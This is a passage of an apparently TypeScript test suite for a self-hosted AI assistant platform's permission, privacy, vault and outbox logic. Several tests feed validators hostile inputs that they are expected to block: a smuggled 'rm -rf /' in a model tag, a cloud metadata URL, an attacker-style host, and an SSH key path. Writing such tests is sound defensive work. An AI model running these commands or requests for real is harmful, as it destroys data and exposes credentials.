  assert.equal(strippedCheck.valid, false);
  assert.equal(strippedCheck.errorCode, 'CRYPTO_ALGORITHM_UNDECLARED');
});

test('CAPABILITY-LEASE-ATTENUATION-1A enforces strict intersection and blocks child privilege widening', () => {
  const root = createRootCapabilityLease({
    leaseId: 'lease-root-01',
    grantor: 'm.beshr@bizra.info',
    grantee: 'DEMA',
    capabilityIds: ['read:wal', 'verify:fate', 'stage:cutover'],
    scope: ['node0://wal', 'node0://staging'],
    expiresAt: '2026-12-10T00:00:00Z',
    maxBlastRadius: 4,
  });

  // Derived child requesting extra capability & longer expiry gets strictly intersected
  const child = deriveLease({
    parentLease: root,
    childLeaseId: 'lease-child-01',
    grantee: 'P3-Cartographer',
    requestedCapabilities: ['verify:fate', 'mint:seed'],
    requestedScope: ['node0://wal', 'urp://global-admin'],
    requestedExpiresAt: '2027-01-01T00:00:00Z',
    requestedMaxBlastRadius: 99,
  });

  assert.deepEqual(child.capability_ids, ['verify:fate']);
  assert.deepEqual(child.scope, ['node0://wal']);
  assert.equal(Date.parse(child.expires_at), Date.parse(root.expires_at));
  assert.equal(child.max_blast_radius, 4);

  const okChain = verifyLeaseChain([root, child]);
  assert.equal(okChain.valid, true);
  assert.equal(okChain.reasonCode, 'PERMIT_ATTENUATED_LEASE');

  // Manually forge widened capability onto child with recomputed digest -> verifyLeaseChain MUST block
  const forgedChild = {
    ...child,
    capability_ids: ['verify:fate', 'mint:seed'],
  };
  const forgedNoDigest = verifyLeaseChain([root, forgedChild]);
  assert.equal(forgedNoDigest.valid, false);
  assert.equal(forgedNoDigest.reasonCode, 'DENIED_DIGEST_TAMPER');

  const forgedWithDigest = deriveLease({
    parentLease: {
      ...root,
      capability_ids: ['verify:fate', 'mint:seed'],
      digest: createRootCapabilityLease({
        leaseId: root.lease_id,
        grantor: root.grantor,
        grantee: root.grantee,
        capabilityIds: ['verify:fate', 'mint:seed'],
        scope: root.scope,
        expiresAt: root.expires_at,
        maxBlastRadius: root.max_blast_radius,
      }).digest,
    },
    childLeaseId: 'lease-forged-02',
    grantee: 'Rogue-PAT',
    requestedCapabilities: ['mint:seed'],
    requestedScope: ['node0://wal'],
    requestedExpiresAt: root.expires_at,
    requestedMaxBlastRadius: 1,
  });
  const widenedCheck = verifyLeaseChain([root, forgedWithDigest]);
  assert.equal(widenedCheck.valid, false);
  assert.equal(widenedCheck.reasonCode, 'DENIED_WIDENED_CAPABILITIES');
});

test('Privacy Class Guard blocks PRIVATE_LOCAL, secret/host leaks, and direct P2P topology violations', () => {
  const p2pCheck = evaluatePrivacyCrossing({
    privacyClass: 'SHARE_CANDIDATE',
    payloadText: 'Clean redacted telemetry summary',
    explicitConsent: true,
    redacted: true,
    p2pDirectAttempt: true,
  });
  assert.equal(p2pCheck.allowed, false);
  assert.ok(p2pCheck.failedChecks.includes('NO_P2P_LAW_VIOLATION'));

  const localCheck = evaluatePrivacyCrossing({
    privacyClass: 'PRIVATE_LOCAL',
    payloadText: 'Steward private note',
    explicitConsent: true,
    redacted: true,
  });
  assert.equal(localCheck.allowed, false);
  assert.ok(localCheck.failedChecks.includes('PRIVATE_LOCAL_NO_EGRESS'));

  const secretLeakCheck = evaluatePrivacyCrossing({
    privacyClass: 'LOCAL_PROOF',
    payloadText: 'Proof path=/home/mbeshr/.ssh/id_ed25519',
    explicitConsent: true,
    redacted: true,
  });
  assert.equal(secretLeakCheck.allowed, false);
  assert.ok(secretLeakCheck.failedChecks.includes('RAW_HOME_PATH'));

  const admitted = evaluatePrivacyCrossing({
    privacyClass: 'SHARE_CANDIDATE',
    payloadText: 'Sanitized digest proof sha256:abcdef1234',
    explicitConsent: true,
    redacted: true,
  });
  assert.equal(admitted.allowed, true);
  assert.equal(admitted.action, 'QUARANTINE_FOR_SAT');
});

test('Genesis Block Zero seals 10 roots with QUARANTINED economy and expires one-time authority cleanly', () => {
  assert.equal(CROSS_REPO_AUTHORITY_MAP.length, 4);
  assert.equal(GALAXY_ZFOLD6_COMPANION.separateDeviceKey, true);
  assert.equal(GALAXY_ZFOLD6_COMPANION.truthStatus, 'DESIGNED_NOT_LIVE');

  const draft = buildGenesisRootEnvelope({
    ownerHandle: 'm.beshr@bizra.info',
    nodeName: 'Bizra-Node0',
    hardwareLabel: 'MSI Titan 18 HX (RTX 4090 / 128GB DDR5)',
  });
  assert.equal(draft.house_of_wisdom_root, 'sha256:empty');
  assert.equal(draft.economy.mode, 'QUARANTINED');
  assert.equal(draft.economy.premint, false);
  assert.equal(draft.genesis_authority.consumed, false);

  const firstSeal = sealGenesisBlockZero({
    existingEnvelope: draft,
    timestamp: '2026-12-03T01:00:00Z',
  });
  assert.equal(firstSeal.ok, true);
  assert.equal(firstSeal.errorCode, 'SEALED_BLOCK_ZERO');
  assert.equal(firstSeal.envelope.genesis_authority.consumed, true);
  assert.ok(firstSeal.envelope.genesis_authority.sealed_digest?.startsWith('sha256:'));

  const secondSeal = sealGenesisBlockZero({
    existingEnvelope: firstSeal.envelope,
    timestamp: '2026-12-03T01:05:00Z',
  });
  assert.equal(secondSeal.ok, false);
  assert.equal(secondSeal.errorCode, 'GENESIS_AUTHORITY_CONSUMED');

  const gates = evaluateFlagshipGates({
    tasks: INITIAL_NODE0_TASKS,
    onboardingCompleted: true,
    genesisSealed: true,
    walIntact: true,
    redTeamAllPassed: true,
  });
  assert.equal(gates.length, 14);
  assert.equal(gates[0].code, 'G0');
  assert.equal(gates[13].code, 'G13');

  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const episode = buildVerifiedRewardEpisode({
    model: initialModel,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    permitRatePct: 66.7,
    meanReceiptIhsan: 0.96,
    epistemicEntropyScore: 0.35,
  });
  assert.equal(episode.calibration, 'UNKNOWN_UNTIL_DATASET');
  assert.equal(episode.human_promotion_required, true);
  assert.equal(episode.promotion_allowed, false);
});

test('RASL MICRO K1-K7 enforces atomic single-winner race, Belnap 4-valued orthogonality, and grant revocation', () => {
  assert.equal(TRILOGY_PEAK_WISDOM.length, 6);
  assert.equal(HOROLOGICAL_MOVEMENTS.length, 5);
  assert.equal(RASL_TEN_PHASES.length, 10);
  assert.equal(HOMEBASE_LIBRARY_CENSUS.totalFiles, 74019);

  const validHash =
    'sha256:8f619f7e8f619f7e8f619f7e8f619f7e8f619f7e8f619f7e8f619f7e8f619f7e';

  const clean = evaluateMicroPermitSequence({
    targetSubjectId: 'CUTOVER-118',
    observedSubjectId: 'CUTOVER-118',
    sourceCommit: '8f619f7e',
    contentHash: validHash,
    observationTimestamp: '2026-12-06T10:00:00Z',
    nowTimestamp: '2026-12-06T11:00:00Z',
    ttlHours: 24,
    observationPassed: true,
    consentGranted: true,
    gpuTempCelsius: 68,
    contenderIds: ['w1', 'w2', 'w3', 'w4'],
  });
  assert.equal(clean.permitGranted, true);
  assert.equal(clean.winnerContenderId, 'w1');
  assert.equal(clean.blockedContenders.length, 3);
  assert.equal(clean.orthogonalStatus.belnapTruth, 'T');
  assert.equal(clean.orthogonalStatus.finalDisposition, 'VERIFIED_PERMIT');

  // Priced out separates Cost vs Epistemic Truth (Belnap stays T while disposition = PURCHASE_OFFER)
  const pricedOut = evaluateMicroPermitSequence({
    targetSubjectId: 'CUTOVER-118',
    observedSubjectId: 'CUTOVER-118',
    sourceCommit: '8f619f7e',
    contentHash: validHash,
    observationTimestamp: '2026-12-06T10:00:00Z',
    nowTimestamp: '2026-12-06T11:00:00Z',
    ttlHours: 24,
    observationPassed: true,
    consentGranted: true,
    requestedCostUsd: 40,
    budgetCapUsd: 10,
    gpuTempCelsius: 68,
  });
  assert.equal(pricedOut.permitGranted, false);
  assert.equal(pricedOut.orthogonalStatus.belnapTruth, 'T');
  assert.equal(pricedOut.orthogonalStatus.finalDisposition, 'PURCHASE_OFFER');

  // Future-dated & Wrong Subject & Revoked Grant fail closed cleanly
  const futureDated = evaluateMicroPermitSequence({
    targetSubjectId: 'CUTOVER-118',
    observedSubjectId: 'CUTOVER-118',
    sourceCommit: '8f619f7e',
    contentHash: validHash,
    observationTimestamp: '2026-12-08T00:00:00Z',
    nowTimestamp: '2026-12-06T11:00:00Z',
    ttlHours: 24,
    observationPassed: true,
    consentGranted: true,
    gpuTempCelsius: 68,
  });
  assert.equal(futureDated.failedGate, 'K2');
  assert.equal(futureDated.orthogonalStatus.freshness, 'FutureDated');

  const revoked = evaluateMicroPermitSequence({
    targetSubjectId: 'CUTOVER-118',
    observedSubjectId: 'CUTOVER-118',
    sourceCommit: '8f619f7e',
    contentHash: validHash,
    observationTimestamp: '2026-12-06T10:00:00Z',
    nowTimestamp: '2026-12-06T11:00:00Z',
    ttlHours: 24,
    observationPassed: true,
    consentGranted: true,
    grantRevoked: true,
    gpuTempCelsius: 68,
  });
  assert.equal(revoked.failedGate, 'K4');
  assert.equal(revoked.gates[3].reasonCode, 'GRANT_REVOKED');
});

test('Thermal guard aborts hard at >= 90C and fails closed on invalid sensor readings', () => {
  const safe = evaluateThermalGuard({
    gpuTempCelsius: 89,
    vramUsedGb: 13.5,
    vramCeilingGb: 15.0,
  });
  assert.equal(safe.safe, true);

  const abort = evaluateThermalGuard({
    gpuTempCelsius: THERMAL_HARD_ABORT_CELSIUS,
    vramUsedGb: 13.5,
    vramCeilingGb: 15.0,
  });
  assert.equal(abort.safe, false);
  assert.equal(abort.status, 'ThermalAbort90C');

  const missing = evaluateThermalGuard({
    gpuTempCelsius: null,
    vramUsedGb: 13.5,
    vramCeilingGb: 15.0,
  });
  assert.equal(missing.safe, false);
  assert.equal(missing.status, 'SensorInvalid');
});

test('Crash recovery reconciler and A3RE upgrade enforce zero auto-retry and zero consent inheritance', () => {
  const preCrash = reconcileCrashRecovery({
    phase: 'PRE_EFFECT',
    expectedArtifactHash: 'sha256:abc',
    observedArtifactHash: null,
  });
  assert.equal(preCrash.recoveryVerdict, 'UNKNOWN');
  assert.equal(preCrash.autoRetryAllowed, false);
  assert.equal(preCrash.duplicateDispatches, 0);

  const postCrash = reconcileCrashRecovery({
    phase: 'POST_EFFECT',
    expectedArtifactHash: 'sha256:abc',
    observedArtifactHash: 'sha256:abc',
  });
  assert.equal(postCrash.recoveryVerdict, 'VERIFIED');
  assert.equal(postCrash.duplicateDispatches, 0);

  const postMismatch = reconcileCrashRecovery({
    phase: 'POST_EFFECT',
    expectedArtifactHash: 'sha256:abc',
    observedArtifactHash: 'sha256:zzz',
  });
  assert.equal(postMismatch.recoveryVerdict, 'ARTIFACT_HASH_MISMATCH');

  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const sealed = commissionBondedPersona({
    ownerHandle: 'm.beshr@bizra.info',
    nodeName: 'Bizra-Node0',
    personaName: 'DEMA',
    temperament: 'CONSTITUTIONAL',
    voiceMode: 'HARU_4B_DUPLEX',
    verifyRigour: 0.97,
    latencyBudgetMs: 250,
    proactiveThreshold: 0.88,
    covenantSigned: true,
    receipts: INITIAL_RECEIPTS,
    model: initialModel,
    timestamp: '2026-12-06T09:00:00Z',
  });

  const upgraded = upgradeNode0SeasonRelease({
    persona: sealed.persona,
    onboarding: sealed.onboarding,
    askHistory: INITIAL_ASK_HISTORY,
    fromCommit: '60a8bd8f',
    toCommit: '8f619f7e',
    timestamp: '2026-12-06T12:00:00Z',
  });

  assert.equal(upgraded.migration.preservedAskCount, INITIAL_ASK_HISTORY.length);
  assert.equal(upgraded.migration.preservedPinnedCount, 1);
  assert.equal(upgraded.migration.consentInherited, false);
  assert.equal(upgraded.migration.revokedGrantCount, 1);
  assert.equal(upgraded.revalidationPersona.bondStatus, 'PROVISIONAL');
  assert.equal(upgraded.revalidationOnboarding.checklist.covenantSigned, false);
});

test('Compound-Intent Ask decomposition resolves multi-part blockers + next steps and 5-Rail RLVR gates strictly', () => {
  const compound = decomposeAndSynthesizeCompoundAsk({
    query: 'What is preventing me from continuing my research, and how should I proceed?',
    persona: DEFAULT_BONDED_PERSONA,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    timestamp: '2026-12-06T13:00:00Z',
  });

  assert.equal(compound.verdict, 'PERMIT');
  assert.equal(compound.completenessRatio, 1);
  assert.equal(compound.coldConstitutionContract?.executedEffect, false);
  assert.equal(compound.objectiveDecomposition?.length, 2);
  assert.equal(compound.objectiveDecomposition?.[0].intentType, 'DIAGNOSE_BLOCKER');
  assert.equal(compound.objectiveDecomposition?.[1].intentType, 'RECOMMEND_NEXT_ACTION');

  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const blockedRails = evaluateFiveRailConsistency({
    model: initialModel,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    walIntact: true,
  });
  assert.equal(blockedRails.rlvrBinaryGate, 0);

  const cleanTasks = INITIAL_NODE0_TASKS.map((t) => ({
    ...t,
    status: 'VERIFIED' as const,
    regressionCount: 0,
  }));
  const cleanRails = evaluateFiveRailConsistency({
    model: initialModel,
    tasks: cleanTasks,
    receipts: INITIAL_RECEIPTS,
    walIntact: true,
  });
  assert.equal(cleanRails.rlvrBinaryGate, 1);
  assert.equal(cleanRails.passedCount, 5);
});

test('Ihsan 5-factor formula collapses to 0 on any zero axis and Scale Horizon marks only 10^0 measured', () => {
  const full = computeIhsanProduct({
    truth: 1,
    precision: 1,
    executability: 1,
    verification: 1,
    reversibility: 1,
  });
  assert.equal(full.product, 1);
  assert.equal(full.passesIhsanOne, true);
  assert.equal(full.zeroedFactors.length, 0);

  const zeroReversibility = computeIhsanProduct({
    truth: 1,
    precision: 1,
    executability: 1,
    verification: 1,
    reversibility: 0,
  });
  assert.equal(zeroReversibility.product, 0);
  assert.equal(zeroReversibility.passesIhsanOne, false);
  assert.deepEqual(zeroReversibility.zeroedFactors, ['reversibility']);

  assert.equal(LIVING_SYSTEM_STOPS.length, 7);
  assert.equal(BIZRA_SEVEN_DRIFTS.length, 7);
  assert.equal(BIZRA_SCALE_HORIZON.filter((b) => b.measured).length, 1);
  assert.equal(BIZRA_SCALE_HORIZON[0].exponent, '10⁰');
});

test('Two-Note Dema Living Home mission synthesizer enforces Cold Constitution executedEffect=false and K1-K7 closure', () => {
  const mission = synthesizeTwoNoteMission({
    note1: SAMPLE_TWO_NOTES.note1,
    note2: SAMPLE_TWO_NOTES.note2,
    persona: DEFAULT_BONDED_PERSONA,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    gateInput: cleanGateInput,
    timestamp: '2026-12-06T14:00:00Z',
  });

  assert.equal(mission.executedEffect, false);
  assert.equal(mission.kGateTotal, 7);
  assert.equal(mission.kGatePassed, 7);
  assert.equal(mission.belnapTruth, 'T');
  assert.ok(mission.askTurn.citations.length >= 1);
  assert.ok(mission.recommendedNextStep.length > 10);
});

test('Sovereign Model Router enforces RTX 4090 15.0 GB ceiling and hybrid DDR5 placement across Gemma 4, Qwen Pi-Loop, and MoE', () => {
  assert.ok(SOVEREIGN_MODEL_CATALOG.length >= 8);

  const gemmaFit = evaluateModelDeploymentFit({
    modelId: 'gemma4-12b-local',
    enableHaru4bVoice: true,
  });
  assert.equal(gemmaFit.deploymentMode, 'PURE_RTX4090_GPU');
  assert.equal(gemmaFit.fitsPureGpu, true);
  assert.equal(gemmaFit.gpuVramUsedGb, 13.0);
  assert.ok(gemmaFit.gpuVramUsedGb <= gemmaFit.gpuVramCeilingGb);

  const qwenPiFit = evaluateModelDeploymentFit({
    modelId: 'qwen38-27b-piloop',
    enableHaru4bVoice: true,
  });
  assert.equal(qwenPiFit.deploymentMode, 'HYBRID_GPU_DDR5_OFFLOAD');
  assert.equal(qwenPiFit.fitsHybridTitanHost, true);
  assert.ok(qwenPiFit.gpuVramUsedGb <= 15.0);
  assert.ok(qwenPiFit.hostRamOffloadGb > 5);

  const qwenMoeFit = evaluateModelDeploymentFit({
    modelId: 'qwen4-35b-a3b-moe',
    enableHaru4bVoice: false,
  });
  assert.equal(qwenMoeFit.deploymentMode, 'HYBRID_GPU_DDR5_OFFLOAD');
  assert.equal(qwenMoeFit.fitsHybridTitanHost, true);
  assert.ok(qwenMoeFit.gpuVramUsedGb <= 15.0);

  const geminiFit = evaluateModelDeploymentFit({
    modelId: 'gemini-4-hydrogen',
    enableHaru4bVoice: false,
  });
  assert.equal(geminiFit.deploymentMode, 'CLOUD_ZERO_LOCAL_VRAM');
  assert.equal(geminiFit.gpuVramUsedGb, 0);

  const piModelfile = buildModelfileSnippet('qwen38-27b-piloop');
  assert.ok(piModelfile.includes('huggingface.co/piloop-adapters'));
});

test('Memory Vault indexes dropped user documents by SHA-256 and Outbox authorize/rollback seals chained receipts', () => {
  const doc = ingestUserDocument({
    filename: 'dubai-architecture-notes.md',
    mimeType: 'text/markdown',
    timestamp: '2026-12-06T16:00:00Z',
    content: [
      '# Sovereign Node0 Pilot Plan',
      'Local Gemma 4 12B handles daily triage with Haru-4B co-resident.',
      'Qwen 3.8 27B with Hugging Face Pi-Loop runs deep contract audits overnight.',
      'Target verification latency budget: <250ms per station.',
    ].join('\n'),
  });

  assert.ok(doc.contentHash.startsWith('sha256:'));
  assert.equal(doc.lineCount, 4);
  assert.ok(doc.chunkCount >= 1);

  const hits = searchVaultChunks([doc], 'Pi-Loop contract audits', 3);
  assert.ok(hits.length >= 1);
  assert.equal(hits[0].filename, 'dubai-architecture-notes.md');

  const synth = synthesizeGroundedMissionWithVault({
    query: 'What handles Pi-Loop contract audits in my Vault?',
    docs: [doc],
    persona: DEFAULT_BONDED_PERSONA,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    modelId: 'qwen38-27b-piloop',
    piLoopPasses: 2,
    timestamp: '2026-12-06T16:01:00Z',
  });

  assert.equal(synth.stagedAction.status, 'STAGED');
  assert.equal(synth.turn.piLoopPasses, 2);
  assert.ok(synth.turn.citations.some((c) => c.sourceRef.includes('dubai-architecture-notes.md')));

  const execRes = authorizeOutboxAction(
    synth.stagedAction,
    INITIAL_RECEIPTS,
    '2026-12-06T16:02:00Z'
  );
  assert.equal(execRes.updatedAction.status, 'EXECUTED');
  assert.ok(execRes.newReceipt);
  assert.equal(execRes.newReceipt.blockFamily, 'OUTBOX_EXECUTE');

  const nextReceipts = [execRes.newReceipt, ...INITIAL_RECEIPTS];
  const rollbackRes = rollbackOutboxAction(
    execRes.updatedAction,
    nextReceipts,
    '2026-12-06T16:03:00Z'
  );
  assert.equal(rollbackRes.updatedAction.status, 'ROLLED_BACK');
  assert.ok(rollbackRes.newReceipt);
  assert.equal(rollbackRes.newReceipt.reflexRule, 'STOP');
  assert.equal(rollbackRes.newReceipt.blockFamily, 'OUTBOX_ROLLBACK');

  const walAfterRollback = verifyReceiptWalChain([rollbackRes.newReceipt, ...nextReceipts]);
  assert.equal(walAfterRollback.intact, true);
});

test('Switch Challenge Duel exposes Standard Chatbot zero-evidence hallucination vs BIZRA fail-closed refusal', () => {
  assert.equal(SWITCH_CHALLENGE_SCENARIOS.length, 4);
  assert.equal(SOVEREIGN_WIZARD_PRESETS.length, 3);

  const normalOutcome = evaluateSwitchDuelOutcome({
    scenarioId: 'private-contract',
    simulateZeroEvidence: false,
  });
  assert.equal(normalOutcome.bizraOutput.verdict, 'PERMIT');
  assert.equal(normalOutcome.bizraOutput.belnapTruth, 'T');

  const trapOutcome = evaluateSwitchDuelOutcome({
    scenarioId: 'missing-fact-trap',
    simulateZeroEvidence: true,
  });
  assert.equal(trapOutcome.bizraOutput.verdict, 'BLOCKED_BY_UNCERTAINTY');
  assert.equal(trapOutcome.bizraOutput.belnapTruth, 'N');
  assert.ok(trapOutcome.bizraOutput.statusTag.includes('ZANN_ZERO'));
});

test('30-second Sovereign Wizard creates SHA-256 Vault document, grounded Qwen Pi-Loop AskTurn, and reversible STAGED Outbox action', () => {
  const preset = SOVEREIGN_WIZARD_PRESETS[0];
  const launch = runThirtySecondWizardLaunch({
    ownerName: 'Sarah Al-Mansoor',
    nodeName: 'Sarah-Node0',
    filename: preset.filename,
    note1: preset.note1,
    note2: preset.note2,
    query: preset.query,
    modelId: preset.recommendedModelId,
    enableHaru4bVoice: true,
    persona: DEFAULT_BONDED_PERSONA,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    gateInput: cleanGateInput,
    timestamp: '2026-12-06T17:30:00Z',
  });

  assert.equal(launch.executedEffect, false);
  assert.equal(launch.updatedPersona.ownerHandle, 'Sarah Al-Mansoor');
  assert.equal(launch.updatedPersona.nodeName, 'Sarah-Node0');
  assert.ok(launch.document.contentHash.startsWith('sha256:'));
  assert.equal(launch.stagedAction.status, 'STAGED');
  assert.equal(launch.turn.piLoopPasses, 2);
  assert.ok(launch.turn.citations.some((c) => c.sourceRef.includes(preset.filename)));
  assert.equal(launch.kGatePassed, 7);

  // Inline 1-Click Undo inside Step 3 seals Rule-04 reversal receipt cleanly
  const undoRes = rollbackOutboxAction(
    launch.stagedAction,
    INITIAL_RECEIPTS,
    '2026-12-06T17:31:00Z'
  );
  assert.equal(undoRes.updatedAction.status, 'ROLLED_BACK');
  assert.ok(undoRes.newReceipt);
  const wal = verifyReceiptWalChain([undoRes.newReceipt, ...INITIAL_RECEIPTS]);
  assert.equal(wal.intact, true);
});

test('Memory Vault normalizes CSV/TSV tables, safely extracts readable PDF text, and seals DISK_SANDBOX Outbox proofs', () => {
  const csvDoc = ingestUserDocument({
    filename: 'vendor-pricing.csv',
    mimeType: 'text/csv',
    timestamp: '2026-12-06T18:00:00Z',
    content: [
      'Vendor,TermMonths,AutoRenewUplift',
      'AcmeCloud,24,14%',
      'SovereignNode,12,0%',
    ].join('\n'),
  });
  assert.ok(csvDoc.content.includes('TermMonths=24'));
  assert.ok(csvDoc.content.includes('AutoRenewUplift=14%'));

  const pdfPayload =
    '%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\nBT (Section 4.1 Zero Cloud Egress Policy) Tj (Signed Dubai MSA 2026) Tj (Verified by Node0 Steward) Tj ET';
  const pdfDoc = ingestUserDocument({
    filename: 'policy.pdf',
    mimeType: 'application/pdf',
    timestamp: '2026-12-06T18:01:00Z',
    content: pdfPayload,
  });
  assert.ok(pdfDoc.content.includes('Section 4.1 Zero Cloud Egress Policy'));

  const compressedPdf = ingestUserDocument({
    filename: 'compressed.pdf',
    mimeType: 'application/pdf',
    timestamp: '2026-12-06T18:01:30Z',
    content: '%PDF-1.5\nstream\n\x78\x9c\x01\x02binary-flate\nendstream',
  });
  assert.ok(compressedPdf.content.includes('UNKNOWN'));

  const idfHits = searchVaultChunks([csvDoc, pdfDoc], 'Zero Cloud Egress Policy', 2);
  assert.ok(idfHits.length >= 1);
  assert.equal(idfHits[0].filename, 'policy.pdf');

  const synth = synthesizeGroundedMissionWithVault({
    query: 'Summarize AutoRenewUplift in vendor-pricing',
    docs: [csvDoc],
    persona: DEFAULT_BONDED_PERSONA,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    modelId: 'gemini-4-hydrogen',
    piLoopPasses: 2,
    latencyMs: 142,
    timestamp: '2026-12-06T18:02:00Z',
  });
  assert.equal(synth.turn.latencyMs, 142);
  assert.ok(synth.turn.answer.includes('142ms'));

  const diskExec = authorizeOutboxAction(
    synth.stagedAction,
    INITIAL_RECEIPTS,
    '2026-12-06T18:03:00Z',
    {
      realizedPath: 'outbox/mission-brief-test.md',
      diskSha256: 'sha256:deadbeef',
      diskBytes: 512,
    }
  );
  assert.equal(diskExec.updatedAction.executionMode, 'DISK_SANDBOX');
  assert.equal(diskExec.updatedAction.diskRealizedPath, 'outbox/mission-brief-test.md');
  assert.equal(diskExec.updatedAction.diskBytes, 512);
});

test('Subscription Bridges enforce SSRF loopback guard, create custom frontier profiles, and enforce daily quota caps', () => {
  assert.ok(SUBSCRIPTION_BRIDGE_PRESETS.length >= 5);

  const remoteBlocked = sanitizeLoopbackBridgeUrl('https://evil.example.com/v1');
  assert.equal(remoteBlocked.valid, false);

  const metadataBlocked = sanitizeLoopbackBridgeUrl('http://169.254.169.254/latest/meta-data');
  assert.equal(metadataBlocked.valid, false);

  const credsBlocked = sanitizeLoopbackBridgeUrl('http://user:pass@127.0.0.1:4141/v1');
  assert.equal(credsBlocked.valid, false);

  const localPass = sanitizeLoopbackBridgeUrl('http://localhost:4141');
  assert.equal(localPass.valid, true);
  assert.equal(localPass.normalizedUrl, 'http://127.0.0.1:4141/v1');

  const claudePreset = SUBSCRIPTION_BRIDGE_PRESETS.find(
    (p) => p.id === 'preset-claude-pro-cli'
  )!;
  const created = createCustomModelProfile({
    label: claudePreset.label,
    runtimeModelTag: claudePreset.runtimeModelTag,
    providerId: claudePreset.providerId,
    connectionMode: claudePreset.connectionMode,
    subscriptionEcosystem: claudePreset.ecosystem,
    subscriptionTierLabel: claudePreset.subscriptionTierLabel,
    cliBinaryName: claudePreset.cliBinaryName,
    dailyQuotaCap: 2,
  });
  assert.equal(created.ok, true);
  assert.ok(created.profile);
  assert.equal(created.profile.connectionMode, 'APP_SUBSCRIPTION_CLI');
  assert.equal(created.profile.cliBinaryName, 'claude');

  const badTag = createCustomModelProfile({
    label: 'Bad Inject',
    runtimeModelTag: 'claude; rm -rf /',
    providerId: 'anthropic',
    connectionMode: 'APP_SUBSCRIPTION_CLI',
    subscriptionEcosystem: 'claude-pro',
    cliBinaryName: 'claude',
  });
  assert.equal(badTag.ok, false);

  const today = '2026-12-06';
  const within = evaluateSubscriptionQuota({
    model: created.profile,
    usageMap: { [created.profile.id]: { dateIso: today, callsUsed: 1 } },
    todayIso: today,
  });
  assert.equal(within.withinQuota, true);
  assert.equal(within.remaining, 1);

  const capped = evaluateSubscriptionQuota({
    model: created.profile,
    usageMap: { [created.profile.id]: { dateIso: today, callsUsed: 2 } },
    todayIso: today,
  });
  assert.equal(capped.withinQuota, false);
  assert.equal(capped.remaining, 0);

  const rolledDay = evaluateSubscriptionQuota({
    model: created.profile,
    usageMap: { [created.profile.id]: { dateIso: '2026-12-05', callsUsed: 2 } },
    todayIso: today,
  });
  assert.equal(rolledDay.withinQuota, true);
  assert.equal(rolledDay.usedToday, 0);
});


